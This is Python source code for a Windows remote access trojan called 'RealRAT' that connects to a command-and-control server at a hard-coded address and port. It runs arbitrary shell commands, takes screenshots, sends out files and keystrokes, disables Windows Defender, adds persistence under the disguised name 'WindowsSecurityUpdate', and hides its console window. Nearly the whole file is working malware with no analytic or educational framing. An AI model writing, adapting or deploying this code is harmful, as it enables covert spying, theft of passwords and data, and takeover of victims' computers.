import socket
import subprocess
import json
import os
import sys
import threading
import time
import base64
import mss
import winreg
import ctypes

C2_HOST = "192.168.1.100" 
C2_PORT = 4444

class RealRAT:
    def __init__(self):
        self.sock = None
        self.connected = False
        
    def connect(self):
        while True:
            try:
                self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.sock.connect((C2_HOST, C2_PORT))
                self.connected = True
                print("[RAT] Connected to C2")
                return True
            except:
                time.sleep(10)
    
    def send_beacon(self, data):
        try:
            self.sock.send(json.dumps(data).encode())
            return True
        except:
            self.connected = False
            return False
    
    def execute_cmd(self, command):
        try:
            result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
            return result.stdout + result.stderr
        except Exception as e:
            return str(e)
    
    def take_screenshot(self):
        try:
            with mss.mss() as sct:
                screenshot = sct.shot(output="temp.png")
                with open("temp.png", "rb") as f:
                    img_data = base64.b64encode(f.read()).decode()
                os.remove("temp.png")
                return img_data
        except:
            return None
    
    def upload_file(self, filepath):
        try:
            with open(filepath, "rb") as f:
                file_data = base64.b64encode(f.read()).decode()
            return file_data, os.path.basename(filepath)
        except:
            return None, None
    
    def download_file(self, url, save_path):
        try:
            import requests
            r = requests.get(url, timeout=30)
            with open(save_path, "wb") as f:
                f.write(r.content)
            return f"Downloaded to {save_path}"
        except:
            return "Download failed"
    
    def add_persistence(self):
        try:
            exe_path = sys.executable
            key = winreg.HKEY_CURRENT_USER
            subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
            handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(handle, "WindowsSecurityUpdate", 0, winreg.REG_SZ, exe_path)
            winreg.CloseKey(handle)
            
            startup = os.path.expanduser("~/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup")
            import shutil
            shutil.copy(exe_path, os.path.join(startup, "WindowsSecurityUpdate.exe"))
            return "[+] Persistence added"
        except:
            return "[-] Persistence failed"
    
    def disable_defender(self):
        try:
            commands = [
                'powershell Set-MpPreference -DisableRealtimeMonitoring $true',
                'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f'
            ]
            for cmd in commands:
                subprocess.run(cmd, shell=True, capture_output=True)
            return "[+] Defender disabled"
        except:
            return "[-] Defender disable failed"
    
    def keylogger_start(self):
        try:
            from pynput.keyboard import Listener
            log = ""
            def on_press(key):
                nonlocal log
                try:
                    log += str(key.char)
                except:
                    if key == key.space:
                        log += " "
                    elif key == key.enter:
                        self.send_beacon({'type': 'keylog', 'data': log})
                        nonlocal log
                        log = ""
            Listener(on_press=on_press).start()
            return "[+] Keylogger started"
        except:
            return "[-] Keylogger failed"
    
    def reverse_shell(self, command):
        return self.execute_cmd(command)
    
    def run(self):
        while True:
            if not self.connected:
                self.connect()
            
            try:
                self.send_beacon({'type': 'heartbeat', 'timestamp': time.time()})
                
                self.sock.settimeout(5)
                try:
                    data = self.sock.recv(65536).decode()
                    if data:
                        cmd_json = json.loads(data)
                        command = cmd_json.get('cmd', '')
                        
                        if command.startswith('shell '):
                            cmd_to_run = command[6:]
                            output = self.reverse_shell(cmd_to_run)
                            self.send_beacon({'type': 'cmd_output', 'output': output})
                        
                        elif command == 'screenshot':
                            img = self.take_screenshot()
                            if img:
                                self.send_beacon({'type': 'screenshot', 'data': img})
                        
                        elif command.startswith('download '):
                            filepath = command[9:]
                            file_data, filename = self.upload_file(filepath)
                            if file_data:
                                self.send_beacon({'type': 'file_upload', 'data': file_data, 'filename': filename})
                        
                        elif command == 'persist':
                            result = self.add_persistence()
                            self.send_beacon({'type': 'cmd_output', 'output': result})
                        
                        elif command == 'disable_av':
                            result = self.disable_defender()
                            self.send_beacon({'type': 'cmd_output', 'output': result})
                        
                        elif command == 'keylog':
                            result = self.keylogger_start()
                            self.send_beacon({'type': 'cmd_output', 'output': result})
                            
                except socket.timeout:
                    pass
                    
            except Exception as e:
                self.connected = False
            
            time.sleep(10)

if __name__ == "__main__":
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    
    rat = RealRAT()
    rat.run()